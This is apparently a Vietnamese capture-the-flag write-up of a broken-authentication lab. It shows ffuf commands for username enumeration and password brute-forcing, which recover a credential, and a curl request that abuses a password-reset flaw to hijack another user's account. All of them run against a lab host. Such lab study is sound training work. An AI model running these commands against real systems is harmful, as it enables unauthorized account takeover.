# Broken Authentication

## Task 3

Vì trang đăng kí có cơ chế check user tồn tại nên dùng fuzz để tận dụng api này xem trên web đang có các user nào
sử dụng lệnh này để tra thử

```bash
ffuf -w /usr/share/wordlists/seclists/Usernames/Names/names.txt -X POST -d "username=FUZZ&email=x&password=x&cpassword=x" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.49.164.212/customers/signup -mr "username already exists"
```

ra được các user phản hồi

```text
admin
robert
simon
steve
```

## Task 4

Nhận thấy api login không giới hạn số lần nhập sai mật khẩu của 1 user, nên tận dụng nó để brutforce

Lưu các user vừa có vào file `valid_usernames.txt` để tiến hành brutforce mật khẩu các user này

chạy lệnh

```bash
ffuf -w valid_usernames.txt:W1,/usr/share/wordlists/seclists/Passwords/Common-Credentials/10_million_password_list_top_100.txt:W2 -X POST -d "username=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.49.164.212/customers/login -fc 200
```

Ra được cặp user pass là `steve/thunder`

## Task 5

Tận dụng lỗ hổng reset mật khẩu của web, web đang sử dụng  logic chi check 2 điều kiện đó là những user và email hợp lệ trong hệ thống nên là trong 1 tài khoản mà mình kiểm soát hoàn toàn có thể sửa theo user của 1 user biết tài khoản rồi thực hiện reset theo email có quyền truy cập để từ đó lấy được link reset mail

tự tạo 1 tài khoản riêng hoặc dùng luôn tài khoản dò được mật khẩu ở đây dùng tài khoản tự tạo
chạy lệnh giả lập reset mật khẩu

```bash
curl 'http://10.49.164.212/customers/reset?email=robert@acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert&email=checkpass@customer.acmeitsupport.thm'
```

Sau khi chạy thì ở màn support ticket của tài khoản đăng nhập sẽ hiển thị link reset mật khẩu, truy cập link lấy được flag

## Task 5
